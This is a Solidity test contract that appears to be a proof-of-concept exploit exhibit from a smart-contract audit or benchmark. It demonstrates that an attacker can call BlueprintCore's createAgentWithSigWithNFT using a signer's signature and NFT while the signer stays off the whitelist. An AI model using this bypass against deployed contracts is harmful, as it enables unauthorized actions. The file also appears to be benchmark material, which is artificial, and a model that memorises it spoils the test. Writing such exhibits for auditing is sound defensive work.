// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_485_L01_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        uint256 pk = 0xA11CE;
        address signer = vm.addr(pk);
        nft.mint(signer, 1);

        bytes32 pid = keccak256("sig_nft_bypass_proj");
        string memory prop = "proposal";
        string memory url = "http://example.com";
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, prop, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        address attacker = address(0xBEEF);
        _attacker(attacker);

        assertFalse(blueprint.isWhitelistUser(signer), "signer unexpectedly whitelisted");

        bytes memory data = abi.encodeWithSelector(
            BlueprintCore.createAgentWithSigWithNFT.selector,
            pid,
            prop,
            address(0),
            url,
            sig,
            1
        );
        bool ok = _bypass("sigNFTNoWhitelist", address(blueprint), data);
        assertTrue(ok, "bypass failed");
        assertFalse(blueprint.isWhitelistUser(signer), "signer should remain non-whitelisted");
    }
}
